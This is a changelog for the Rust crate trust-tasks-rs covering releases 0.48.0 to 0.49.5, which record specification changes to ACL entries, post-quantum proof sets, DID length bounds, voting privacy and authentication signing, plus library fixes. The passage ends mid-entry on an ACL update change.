# Changelog

All notable changes to `trust-tasks-rs` are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/).

**Versioning follows [Semantic Versioning](https://semver.org/) over this
library's own API — not the framework's.** A breaking change to what a consumer
compiles or links against bumps the leading non-zero component (`0.2.x` →
`0.3.0` while below 1.0); anything additive is a patch. That includes changes
that alter *behaviour* against an unchanged wire format: when a specification
starts declaring `proof` REQUIRED, documents a consumer previously accepted are
now rejected, and the library version has to say so.

This scheme is deliberately **decoupled from the `SPEC.md` framework version**,
which the crate version once claimed to track. The two move for different
reasons — a framework revision can change the spec-authoring contract without
touching a single generated type, and the library can break its own API without
any framework change — so tying them meant one number trying to answer two
questions. A document's framework version is carried by each specification's
`targetFrameworkVersion` declaration (SPEC §7.3 item 3), which is where a
consumer should read it.

> **Bumping the leading component is a workspace event.** `trust-tasks-https`,
> `-didcomm`, `-proof`, `-tsp`, `-capability-client` and `-didcomm-v1` each
> depend on `trust-tasks-rs` with a pinned `version` requirement. Moving the
> leading component means updating all six requirements and releasing those
> crates too, in the dependency order `publish.yml` uses. Plan it as one change
> rather than discovering it mid-bump. (`trust-tasks-ceremony` does not depend
> on this crate and is not part of the set.)

## [Unreleased]

## [0.49.5](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.49.4...trust-tasks-rs-v0.49.5) — 2026-12-31


### Specifications

- **rooms/tier**: A room's tier in a statement signed by the room ([#1718](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1718))

* spec(rooms/tier): a room's tier in a statement signed by the room

  `RoomTierStatement` (`rooms/_shared/0.1/tier.schema.json`) states a room's tier
  under the room's own signature, so that a member's agent can check the tier
  against the room's DID document.

  - `rooms/owner/state-tier/0.1`: the owner's key holder signs the statement,
    keeps it, and hands it to the room's hosts.
  - `rooms/tier/put/0.1`: an administrator gives it to a host, which checks it
    and keeps it.
  - `rooms/info/0.6` (extends 0.5): the host passes it on, and the text says how
    a member reads the tier, with and without a statement.



## [0.49.4](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.49.3...trust-tasks-rs-v0.49.4) — 2026-12-29


### Added

- **vault/sign-trust-task**: Sign with a proof set where the recipient needs one ([#1702](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1702))

* spec(vault): sign-trust-task 0.5 can sign with a proof set

  `vault/sign-trust-task` 0.1 to 0.4 fix the proof of the signed envelope to one `eddsa-jcs-2022` proof. A recipient whose DID document is `hybrid` or `pq` refuses that from a principal that publishes an ML-DSA key for the same purpose, and every recipient that applies the posture rules refuses it from a `pq` principal. So a `hybrid` or `pq` identity whose keys stay with its vault maintainer could not sign for such a recipient.

  0.5 lets the maintainer sign with the principal's classical and ML-DSA keys:

  - `signedEnvelope.proof` is a proof set when the recipient is `hybrid` or `pq`, or the principal is `pq`, and one proof otherwise. The caller does not choose the form. It learns which it got from the JSON type, an array or an object, and must accept both and forward the proof unchanged.
  - A principal whose document lists no ML-DSA key is signed for with one proof and no error, as under 0.4.
  - When a set is called for and the maintainer cannot sign with the ML-DSA key the document publishes, it refuses with `notSignable` and the new reason `postQuantumKeyUnavailable`, never answering with the classical proof alone.
  - A recipient whose document cannot be read gets one proof, and the maintainer records its DID.

  Requests are those of 0.4. A maintainer that also serves 0.4 and earlier keeps signing those with one proof. References to 0.4 in the approval specifications now name 0.5.



### Specifications

- **keys, rooms, vta/dids**: Correct what is signed, which proofs a reader needs and who may create ([#1708](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1708))


## [0.49.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.49.2...trust-tasks-rs-v0.49.3) — 2026-12-27


### Added

- **registry/did/rotate**: 0.3 answers that a rotation has started, with a reference to follow ([#1695](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1695))


## [0.49.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.49.1...trust-tasks-rs-v0.49.2) — 2026-12-27


### Specifications

- **rooms**: A record body, a profile and a revocation list may carry a proof set ([#1692](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1692))

Adds rooms/_shared 0.6, where SealedRecordBody.proof and RevocationList.proof
  are one proof or a proof set, with the ML-DSA suites. An author signs with
  every algorithm its DID document publishes for assertionMethod, and readers
  check that it did.

  A room says its readers accept such proofs by listing proofSet in its
  profile's recordMembers. Until it does, an author who publishes an ML-DSA key
  does not write there, and is told why.

  New versions: rooms/keys/seal 0.4, rooms/keys/profile/write 0.4,
  rooms/owner/revoke 0.4, rooms/owner/retire 0.3, rooms/revocations/put 0.2 and
  rooms/revocations/get 0.2. Earlier versions are unchanged apart from links.

- **vtc/elections/show**: 0.9 can show a small group vote and says it is not secret ([#1689](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1689))

* spec(vtc/elections/show): 0.9 can show a small group vote and says it is not secret



## [0.49.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.49.0...trust-tasks-rs-v0.49.1) — 2026-12-25


### Specifications

- **acl**: A suspension cause for a removal that is not a revocation (AclEntry 0.6) ([#1685](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1685))

* spec(acl): a suspension cause for a removal that is not a revocation (AclEntry 0.6)

  A maintainer removes entries other than by revocation, lapse or withdrawal:
  an entry goes when the context it was scoped to, or the identity it was held
  for, is deleted. Its dependants are suspended, but AclEntry 0.5's closed
  `Suspension.cause` list had no value for that departure, so a maintainer had
  to state `revoked`, which tells the reviewing administrator that a revocation
  was made, and a revocation record written, when neither was.

  - acl/_shared/0.6: appends `removed` to `Suspension.cause`; CONVENTIONS §15
    names the removal as a departure that suspends every dependant, tabulates
    each cause (item 8), and §17 says how to render a `removed` suspension to a
    0.5 reader (never with another cause).
  - New versions that pin it, each extending its predecessor: acl/show/0.6,
    acl/list/0.7, acl/suspended/list/0.2, acl/swap-key/0.4 (a rotation moves a
    suspension), acl/revoke/0.5 (a narrowing returns a suspended entry; the
    task itself never suspends with `removed`).
  - acl/grant/0.5, acl/update/0.6 and acl/suspended/re-establish/0.1 stay on
    AclEntry 0.5: none returns a suspended entry.
  - Lowers the acl/revoke member-description ratchet to hold the gain.

- **voting, vta, vtc**: Close gaps in the voting privacy rules ([#1681](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1681))

* spec(voting, vta, vtc): close gaps in the voting privacy rules: ticket count before decryption, no live board size, committed entry in the receipt, rules stated at trustee enrolment



## [0.49.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.48.3...trust-tasks-rs-v0.49.0) — 2026-12-24


### Added

- **acl, auth**: AclEntry 0.5 (claimBy, delegator, redelegate, writer departure), swap-key 0.3, revoke 0.4, step-up show 0.2, challenge 0.2 ([#1663](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1663))

* spec(acl): AclEntry 0.5 — ordinary entries and delegations, claimBy, writer and suspension (acl/grant 0.5, acl/update 0.6, acl/show 0.5, acl/list 0.6)

  Tracks VTI-ACL-002/004/053/071/073 and the bootstrap claim deadline of
  VTI-CLT-014, and the writer-departure draft (VTI-ACL-074 – 079,
  trustoverip/dtgwg-vti-spec#221).

  - acl/_shared 0.5: `delegator` (present only on a delegation) replaces
    `delegatedBy`; adds `redelegate`, maintainer-recorded `writer`,
    `claimBy` and `suspension`; new AclEntryIntent, Suspension, Dependant and
    SuspendedDependant definitions. CONVENTIONS §9 (ordinary entries and
    delegations), §14 (claim deadline), §15 (when a writer departs), §16
    (mapping 0.4 onto 0.5).
  - acl/grant 0.5 takes an AclEntryIntent: the writer can name only itself
    as delegator, an unclaimed writer writes for nobody else
    (writerUnclaimed), redelegate bounded per VTI-ACL-053.
  - acl/update 0.6 amends `redelegate`; never changes delegator, writer or
    claimBy; refuses amending a suspended entry.
  - acl/show 0.5 and acl/list 0.6 return AclEntry 0.5 and never redact a
    member that narrows the entry.
  - Sample documents in other specs move to the new versions; the example
    applications and library READMEs keep their acl/grant/0.3 pins
    (allowlisted) until they move with their code.

- **voting, vtc, vta**: VTI voting privacy (projection digest, commit-reveal, crowd floor, hourly batches) and community/booking task versions ([#1664](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1664))

* spec(voting): text-free manifest projection, commit-then-reveal, crowd floor and hourly board batches

  Follows VTI-VOT-010 – 014, 054, 061 and 066 and VTI-CRD-053.

  voting/_shared/0.5 adds ManifestProjection (title, description, question
  text and option labels replaced by their SHA-256 multihash under the
  `…Digest` member names), TextDigest (base58btc SHA-256 multihash only),
  three board entries (committedCast, revealedCast, ticketCount) and
  crowdFloor and ticketsIssued on ElectionSummary. The manifest digest is the
  SHA-256 multihash of the JCS canonicalization of the manifest's projection,
  so it is identical whether computed from the manifest or the projection
  (CONVENTIONS §10.1).

  voting/election/register/0.5 takes the manifest or its projection, the new
  digest rule and a required crowdFloor (>= 10); refuses a credential roll
  that allows a result before close; states the commit-then-reveal and
  batched-publication lifecycle.

  voting/election/ticket-count/0.1 (new): after close, under a credential
  roll, the community's signed count of tickets issued, appended to the
  board; below the crowd floor nothing of the election is ever disclosed.

  voting/ballot/cast/0.2 (extends 0.1) commits an open cast until close;
  voting/election/close/0.2 (extends 0.1) reveals then tallies, after the
  ticket count under a credential roll; voting/trustees/decrypt/0.2 (extends
  0.1) refuses partials until the count reaches the floor
  (belowCrowdFloor); voting/board/read/0.3 (extends 0.2) and
  voting/board/head/0.2 (extends 0.1) publish only in hourly UTC batches
  and at close.

  vtc/elections/create/0.6 registers through register/0.5 (projection
  SHOULD for private boards), refuses a roll below the floor
  (belowCrowdFloor), cancels before voting opens below it, sends the ticket
  count after close; vtc/elections/certify/0.2 (extends 0.1) refuses while a
  committed cast is unrevealed or the ticket count is missing or below the
  floor.

- **ts, go**: Trust-task-error/0.7 and the two idempotencyKey standard codes ([#1667](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1667))

Publishes trust-task-error/0.7, which extends 0.6 with idempotencyKeyReused
  and idempotencyOutcomeUnknown (SPEC §7.2 item 14, §8.3), and adds both codes to
  all four libraries. The HTTPS binding maps them to 409.

- **spec**: Add the framework 0.8.0 envelope and make it current ([#1665](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1665))

Pins SPEC.md at canonical f80ffa86bcc9. The envelope adds the optional
  idempotencyKey. Specs may declare delivery and retryClass, and the build
  refuses retryClass none on a task with side effects. acl/change-role/0.1 gains
  the declarations Appendix A shows. New spec versions now target 0.8.0.



## [0.48.3](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.48.2...trust-tasks-rs-v0.48.3) — 2026-12-23


### Added

- **keys/unwrap-cek**: A custodian performs the private-key step of opening a JWE and returns the CEK ([#1654](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1654))


### Specifications

- **keys/export-secret**: 0.6 releases an mlkem1024p384 key; keys/create 0.6 creates one ([#1657](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1657))

* spec(keys/export-secret): 0.6 releases an mlkem1024p384 key; keys/create 0.6 creates one

  keys/_shared/0.6 added the `mlkem1024p384` key type (JOSE HPKE-10-KE:
  ML-KEM-1024 + P-384, SHAKE256, AES-256-GCM) but no task could create or
  release one.

  - keys/create 0.6 extends 0.5 on _shared/0.6: accepts the key type.
  - keys/export-secret 0.6 extends 0.5 on _shared/0.6: returns the public
    key and the bare 32-byte seed as `u` + unpadded base64url (_shared/0.6
    §11.4), read by keyType. Release only over an end-to-end channel with
    post-quantum key establishment whose reply is sealed to a key the
    producer holds; otherwise `keys/export-secret:channelNotAccepted`.
    A 0.5 request naming the key is refused with keys:invalidArgument.
  - _shared/0.6 §1, §11.4: the version-cannot-carry-the-type case, and the
    multibase form of both halves (unreleased, edited in place).
  - keys/unwrap-cek 0.1 (unreleased): links follow export-secret 0.6; the
    sentence on keys/create updated.
  - Example key pair is draft-ietf-jose-hpke-pq-pqt-02 Appendix A.6.
  - Bindings regenerated (Rust, TS, Go, Dart).

  Not in this change: vta/dids and vta/contexts/secrets versions that admit
  the key in a DID role or a bundle; keys/show, list, import and
  set-exportability still pin _shared/0.5.

- **auth/oob/redeem**: 0.7 lets a declined login say, after approval, that the approver is not an administrator ([#1656](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1656))

* spec(auth/oob/redeem): 0.7 lets a declined login say the approver is not an administrator

  A service that offers a login session to its administrators only (an
  operator console) declines an approver who is not one. With 0.6 the person
  at the browser, who has just approved on their phone, learns only that the
  request was declined, as though they had refused it themselves.

  0.7 adds an optional `reason` beside `{ "state": "declined" }`, a closed
  list with one value, `notAnAdmin` (service item 3b). It is given only for
  login, only after the approving identity has proved its DID and matched the
  number, and only for a refusal about that identity: never for a number
  mismatch, a failed carried document, an unknown DID, the person declining,
  a cancellation or any deviceEnrol request. The generic
  auth/oob:notAuthorized at prove and respond (CONVENTIONS rule 7) is
  unchanged. A failed membership re-check at redeem is answered
  `{ "state": "declined" }`, as deviceEnrol already is.

  Where `reason` may appear is stated in prose: a schema constraint on the
  other response shapes would keep 0.7 from declaring extends: "0.6".
  CONVENTIONS §6's sentence on declined reasons now names the one exception.

- Approvers sign for authentication (auth/oob/grant 0.5, respond 0.5, approve-response 0.8, task-consent/decision 0.3, vault/sign-trust-task 0.4) ([#1652](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1652))

* spec: approval documents are signed for authentication (auth/oob/grant 0.5, respond 0.5, approve-response 0.8, task-consent/decision 0.3, vault/sign-trust-task 0.4)

  An approver whose identity separates its keys by role (a VTI service DID
  at key assurance level 2 or 3) lists only its attestation keys under
  assertionMethod. Those keys sign only attestation artefacts, and Trust
  Task documents are signed with the operational key, under authentication
  alone (VTI-KEY-081, VTI-KEY-087, VTI-VTA-009). The sign-in grant, the
  step-up approve-response and the task-consent decision all required an
  assertionMethod proof, so such an approver could not sign in to a
  community, enrol a device, answer a step-up or approve a parked task.

  This follows the change claim 0.4 and prove 0.6 made for the service's
  step 1 and step 2 ([#1595](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1595)), on the approver's side:

  - auth/oob/grant 0.5: the member's decision is signed for
    authentication by a key the issuer lists under authentication, and the
    service verifies it against that relationship. The payload is 0.4's.
    Consumer item 6.1 now excludes the approval tasks from delegated
    signing by name, in every version, because the proof purpose no longer
    separates a member's own decision from a document a starter key signs.
  - auth/oob/respond 0.5: carries grant 0.5 only, verified under
    authentication. Payloads and error codes are 0.4's.
  - auth/step-up/approve-response 0.8: the approver's proof (didSigned,
    approverSigned, every denial) is made for authentication. A delegated
    key is still never the approver's; that was never decided by purpose.
  - task-consent/decision 0.3: the decision's proof is made for
    authentication; notAnApprover still refuses a delegated key.
  - vault/sign-trust-task 0.4: the closed list of types signed for
    assertionMethod names versions (grant 0.1-0.4, approve-response
    0.1-0.7, decision 0.1-0.2, confirm/response 0.1); later versions are
    signed for authentication. 0.3 signed every version of those tasks
    for assertionMethod, which the new versions' consumers refuse, and
    omitted auth/oob/grant, whose 0.1-0.4 require assertionMethod.

  None declares extends: the relationship a proof is checked against is
  part of what a consumer checks. Every predecessor remains published, and
  a consumer may accept both. All five target framework 0.7.0.
  confirm/response is retired and gets no new version.

  The auth/oob CONVENTIONS section 5 rule 4 records the change. Text
  references were moved with fix-stale-references, except where the
  referencing text is about assertionMethod or names a value a conforming
  implementation emits: the inline step-up next steps that name
  approve-response/0.7 in expects, and the delegated-key exclusions of
  auth/authenticate 0.5 and auth/signing-key/enroll 0.4. Those are in the
  stale-references allowlist with the reason; they move with each spec's
  next version.

  Bindings regenerated in all four languages.



## [0.48.2](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.48.1...trust-tasks-rs-v0.48.2) — 2026-12-20


### Specifications

- DID members admit 8,192 characters and DID URLs 16,384, for post-quantum did:peer clients ([#1648](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1648))

Raises the registry's DID bound ([#1541](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1541)) from 4,096 to 8,192 characters, and
  the DID URL bound from 8,192 to 16,384. A post-quantum client did:peer:2
  carrying Ed25519, X25519, ML-DSA-65 and ML-KEM-1024 keys and a DIDComm
  service (didcomm/v2;env=pq-hybrid) is about 5,100 characters at the
  longest; with ML-DSA-87, an X-Wing (MLKEM768-X25519) TSP key and a TSP
  service it is about 7,740. 4,096 refuses both; 8,192 admits the longest with
  about 450 to spare. A DID URL is a DID and a fragment, so its bound doubles
  too.

  CONTRIBUTING-SPECS.md "DID and DID URL members" states the new bounds, the
  did:peer:2 arithmetic behind them, and why a did:key-only member (a session
  key) may keep a smaller bound.

  Published versions are not edited. As #1541 and its family PRs did, each
  family adopts the bound in a new version that extends its predecessor (a
  loosened bound is an extension), and a family whose DID is a _shared
  definition raises it in a new _shared version that its tasks re-pin.
  Every new version is the latest of its slug and targets framework 0.7.0.

  New _shared versions: auth/_shared 0.5, auth/step-up/approver/_shared 0.3,
  git-ns/_shared 0.8, hcp/_shared 0.4, messaging/mux/_shared 0.3 (MuxDid
  8,192, proof verificationMethod 16,384), rooms/_shared 0.5.

  New task versions carrying the bound directly: acl/lift-revocation 0.2;
  auth/authenticate 0.5 (principal; sessionKey stays 4,096, a did:key),
  auth/oob/prove 0.7, auth/oob/redeem 0.6, auth/revoke-session 0.4,
  auth/signing-key/authorize 0.3 and enroll 0.4,
  auth/step-up/approver attest 0.3, invite 0.4, list 0.3, redeem/start 0.3,
  revoke 0.3; did-management/account/register 0.3; hcp/grants/fetch-request
  0.3; keys/sign-document 0.6; persona binding/get 1.2, binding/set 1.2,
  contact/put 1.4, disclosure/history 1.2, disclosure/preview 1.2,
  local/binding/set 1.2, profile/compose 1.3; rooms/keys act 0.14, changed
  0.3, label 0.3, list 0.5, profile/read 0.3, profile/write 0.3, read 0.5,
  read-marker/moved 0.3, read-marker/set 0.3, watch 0.4; rooms/owner
  group/add 0.5, group/create 0.3, group/remove 0.6, group/renew 0.4, retire
  0.2, revoke 0.3; vta/dids attest 0.2, get 0.3, resolve 0.3.

  New task versions that only re-pin a raised _shared: auth/signing-key/list
  0.3, auth/step-up/approver enroll 0.3 and redeem/finish 0.3; every latest
  git-ns task (account/list 0.4, activity/list 0.5, bridge/job 0.9,
  bridge/job/list 0.6, drift/resolve 0.6, namespace/list 0.4,
  namespace/reseat 0.6, projection/show 0.5, repo adopt 0.5, archive 0.5,
  create 0.6, list 0.4, transfer 0.5, right break-glass 0.4,
  break-glass-notice 0.4, grant 0.6, issued-by-departed 0.5, list 0.5, ratify
  0.4, revoke 0.6, view 0.8); hcp/management-client get, removal-notice and
  set 0.3; every messaging/mux task 0.3; rooms/keys/browse 0.8.

  maxDocumentBytes rises where the longest DIDs no longer fit: mux
  admin-list and connections responses and attach, event and grant requests
  8 MiB -> 16 MiB; did-management/account/register request 96 KiB -> 128 KiB;
  vta/dids/resolve request 32 KiB -> 64 KiB. keys/sign-document 0.6 restates
  its "Signer DID length" section and its 8,193-character invalid example.

  Bindings regenerated in all four languages.



## [0.48.1](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.48.0...trust-tasks-rs-v0.48.1) — 2026-12-18


### Specifications

- **auth/oob**: Sign the step 1 and step 2 responses for authentication (claim 0.4, prove 0.6) ([#1595](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1595))

The service's claim and prove responses were signed for assertionMethod.
  A service whose identity separates its keys by role (VTI key assurance
  level 2 or 3) holds no assertionMethod key in the process that answers
  sign-in: its attestation key is held by its agent, which signs with it
  only an artefact third parties rely on in their own right. Such a
  service could not answer sign-in at all.

  auth/oob/claim 0.4 and auth/oob/prove 0.6:
  - the service signs step 1 and step 2 with a key its DID document lists
    under authentication, for authentication, addressed to the lock key;
  - the approver verifies them against authentication, and checks that
    the response is addressed to its lock key and answers its own claim
    or prove (recipient and threadId);
  - prove 0.6 states that step 2 is evidence to the approver alone:
    identifiedAs is no attestation that the identity is a member, and a
    party relying on the grant relies on the grant's proof and on
    contextDigest, which covers step 2 as signed, proof included.

  Payloads and every response member are unchanged. Neither version
  declares extends: the relationship the response's proof is checked
  against is part of what a consumer checks. claim 0.3 and prove 0.5
  remain published; a service that can still sign for assertionMethod
  may serve them beside the new versions.

  CONVENTIONS.md section 5 rule 4 records the change and why, and its
  task table links the new versions. grant 0.4, identify 0.2 and
  provision/vta/claim 0.1 keep naming the versions they were written
  against; their entries in the stale-references allowlist say why
  (grant 0.4's contextDigest is over whichever step 2 was sent, and
  respond checks it against the stored digest, so nothing it computes
  or checks moves). Both new versions target framework 0.7.0.

  Bindings regenerated in all four languages.



## [0.48.0](https://github.com/trustoverip/dtgwg-trust-tasks-tf/compare/trust-tasks-rs-v0.47.0...trust-tasks-rs-v0.48.0) — 2026-12-17


### Changed

- **rs**: Drop the serde_with dependency ([#1607](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1607))

TypeUri and TrustTaskCode now implement Serialize (their Display text)
  and Deserialize (through FromStr) with a crate-private macro, in place of
  serde_with's SerializeDisplay / DeserializeFromStr derives. The JSON form
  and the parse-error text are unchanged, pinned by serde_str's tests.

  serde_with listed chrono as an optional dependency, which put the
  unmaintained chrono (RUSTSEC-2026-0543) in every consumer's Cargo.lock.



### Fixed

- **rs,build,go,go-specs,dart**: Refuse a payload that leaves out a required member whose schema admits null ([#1609](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1609))

* fix(rs,build,go,go-specs,dart)!: refuse a payload that leaves out a required member whose schema admits null

  Rust, Go and Dart read a missing required nullable member as null, the same
  as an explicit null, so a payload with no did on vta/contexts/update-did 1.2
  decoded as a request to clear the DID, and re-encoded as a valid one. Each
  generator now refuses the missing key at decode: Rust reads the field
  through a required helper (deserialize_with, no default), Go gives the struct
  an UnmarshalJSON that checks the key, Dart's fromJson throws a
  FormatException. A member that admits null through a null-only oneOf/anyOf
  branch (acl/show's entry) is covered too. Field types do not change.
  TypeScript has no decode step; its docs say to validate first.

- **rs,build**: A bounded string keeps its checked newtype whatever its format ([#1608](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1608))

typify 0.6 applies a string's pattern, minLength and maxLength only when it
  has no format, and treats every format it does not map (uri, email, ...) as a
  plain String, so adding format: uri to a pattern-checked member dropped its
  typed check. trust-tasks-build now drops such a format from the copy typify
  reads when a bound is present, so the member is the newtype whose FromStr and
  Deserialize check the bounds. The published schema keeps its format.



### Specifications

- **provision/vta/redeem**: 0.2 answers not-yet with a next step and 'Not mine' with a response ([#1626](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1626))

0.1 answered a poll before the hand-over with the error pending, and the
  person's refusal with the error rejected. 0.2 answers a held poll with a
  trust-task-next-step naming this task (continuation resubmit, hint a
  PendingHint carrying state and holdExpiresAt as an RFC 3339 instant) and a
  refusal with a second, signed response shape { handle, state: rejected }.
  provision/vta/claim 0.1 keeps naming redeem 0.1, with an allowlist reason.

  Refs trustoverip/dtgwg-trust-tasks-spec#36
  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **credential-exchange/query**: 0.2 answers a consent hold with a next step ([#1631](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1631))

* spec(credential-exchange/query): 0.2 answers a consent hold with a next step

  0.1 answered a query held for the holder's consent with consentRequired,
  an error whose own meaning said it was not a failure. 0.2 answers with a
  trust-task-next-step, continuation proceed, naming credential-exchange/
  present/0.2 as the continuation the holder will send on the thread, and
  adds a complete request example.

  Refs trustoverip/dtgwg-trust-tasks-spec#36

- **persona/disclosure/present**: 1.1 answers a step-up hold with a next step ([#1630](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1630))

1.0 refused a presentation needing an approval it did not hold with the
  error stepUpRequired. 1.1 answers with a trust-task-next-step carrying an
  inline auth/step-up/approve-request/0.7 bound to the previewId, still
  without consuming the preview, drops the code, and adds complete examples.

  Refs trustoverip/dtgwg-trust-tasks-spec#36

- **did-management/agent-name**: Remove and update 0.2 answer a step-up hold with a next step ([#1629](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1629))

0.1 answered a request that lacked operator step-up with the error
  stepUpRequired. 0.2 of each answers with a trust-task-next-step carrying an
  inline auth/step-up/approve-request/0.7 bound to the request, as vta/dids
  does, drops the code, and gives Security & Privacy the four sub-headings.

  Refs trustoverip/dtgwg-trust-tasks-spec#36

- **vault**: Proxy-login, release and sign-trust-task 0.3 answer a step-up hold with a next step ([#1627](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1627))

* spec(vault): proxy-login, release and sign-trust-task 0.3 answer a step-up hold with a next step

  0.2 answered a request its policy held for a step-up with the error
  stepUpRequired, carrying a StepUpChallenge in details. 0.3 answers with a
  trust-task-next-step naming the task itself (continuation resubmit) whose
  hint is the same StepUpChallenge; the producer resubmits with stepUpProof.
  Adds the missing request and response examples, fixes sign-trust-task's
  response example type, and gives sign-trust-task the four Security &
  Privacy sub-headings.

  Refs trustoverip/dtgwg-trust-tasks-spec#36

- **auth/oob/redeem**: 0.5 answers not-yet with a next step and a decline with a response ([#1625](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1625))

0.4 answered a poll before approval with the error pending, and a declined
  or cancelled request with the error declined. The first is a hold, the
  second the exchange's decision. 0.5 answers a held poll with a
  trust-task-next-step naming this task (continuation resubmit, hint a
  PendingHint carrying state and matchNumber) and a declined or cancelled
  request with a third response shape, { state }. Both codes are dropped.

  Refs trustoverip/dtgwg-trust-tasks-spec#36
  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **vrc/relationships/propose**: 0.2 answers a decline as accept false, not an error ([#1624](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1624))

* spec(vrc/relationships/propose): 0.2 answers a decline as accept false, not an error

  0.1 reported the counterparty's decline as the error declined. Whether to
  enter the relationship is the decision the task exists to produce, so 0.2
  drops the code; accept is true or false, relationshipDid is required only on
  acceptance, and a decline may carry a short reason. Adds examples and the
  four Security & Privacy sub-headings.

  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **vetting/request**: 0.2 answers a vetter's decline as decision declined, not an error ([#1622](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1622))

* spec(vetting/request): 0.2 answers a vetter's decline as decision declined, not an error

  0.1 reported the vetter's choice not to take a request as the error
  declined. The choice is the decision the task exists to produce, so 0.2
  drops the code; the response gains a required decision, and requestId is
  required only when the request is accepted. The errors that say a request
  could not be considered stay.

  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **vault/credentials/delete**: 0.2 succeeds on a repeat of the default path and reports changed ([#1619](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1619))

0.1 refused a repeat default-path delete with alreadyDeleted while force was
  already idempotent. 0.2 drops the code, adds a required changed, keeps the
  original graceUntil on a repeat, and fixes the request example's type.

  Refs trustoverip/dtgwg-trust-tasks-spec#38

- **did-management/did/delete**: 0.2 succeeds on an already-deleted slot and reports changed ([#1618](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1618))

* spec(did-management/did/delete): 0.2 succeeds on an already-deleted slot and reports changed

  0.1 refused a repeat delete with alreadyDeleted. 0.2 drops the code, adds a
  required changed to the response, and forbids moving deletedAt on a repeat,
  which would extend the recovery window.

  Refs trustoverip/dtgwg-trust-tasks-spec#38

- **device/disable**: 0.2 answers a repeat with success and changed, never alreadyDisabled ([#1617](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1617))

* spec(device/disable): 0.2 answers a repeat with success and changed, never alreadyDisabled

  0.1 said a retry returns the original disabledAt and also declared
  alreadyDisabled for it. 0.2 drops the code, adds a required changed to the
  response, forbids a second sync event, and gives complete examples.

  Refs trustoverip/dtgwg-trust-tasks-spec#38

- **governance/capability/enable**: 0.2 succeeds on a repeat of what is enabled and reports changed ([#1616](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1616))

* spec(governance/capability/enable): 0.2 succeeds on a repeat of what is enabled and reports changed

  0.1 refused any request for an enabled capability with alreadyEnabled. 0.2
  succeeds with changed: false when the request names exactly what is
  enabled, keeps alreadyEnabled for a capability enabled differently (this
  task does not reconfigure), states consumer conformance, and gives complete
  example documents.

  Refs trustoverip/dtgwg-trust-tasks-spec#38

- **auth/step-up/approve-request**: 0.7 reports a user's decline as a refusal, not an error ([#1613](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1613))

* spec(auth/step-up/approve-request): 0.7 reports a user's decline as a refusal, not an error

  0.6 declared userDeclined, an error response for a request the user reviewed
  and refused. SPEC §8 puts a decision in the success response, so 0.7 drops
  the code: an immediate decline is the acknowledgement's status: refused, a
  later one an approve-response with decision: denied. 0.7 declares maxItems
  on accepts (implied by its three unique values) and no extends, since it
  removes a code. Neutral references move to 0.7; four that describe 0.5's
  inline error form keep 0.5 with an allowlist reason.

  Refs trustoverip/dtgwg-trust-tasks-spec#37

- **acl**: Make acl/update conditional on the entry's version ([#1596](https://github.com/trustoverip/dtgwg-trust-tasks-tf/pull/1596))

An amendment is usually computed from a read, and where one member carries
  several independent things (a capabilities list holding both a narrowing and
  resource-qualified grants) the producer restates what it is not changing.
  Nothing tied the write to the state that was read, so a change made in
  between was silently undone and re-written under the amending party's name:
  a grant removed as a compromise response could come back under another
  administrator's name. The same race exists for act and approve scopes.

  - acl/_shared 0.4: AclEntry gains `version`, REQUIRED, assigned by the
    maintainer on every write by any task and never reused for a subject
    (CONVENTIONS §13). It also bounds the four request-side lists 0.3 left
    unbounded, as the bounds rule asks of a new version.
  - acl/update 0.5 (framework 0.7.0): optional `expectedVersion`; on mismatch
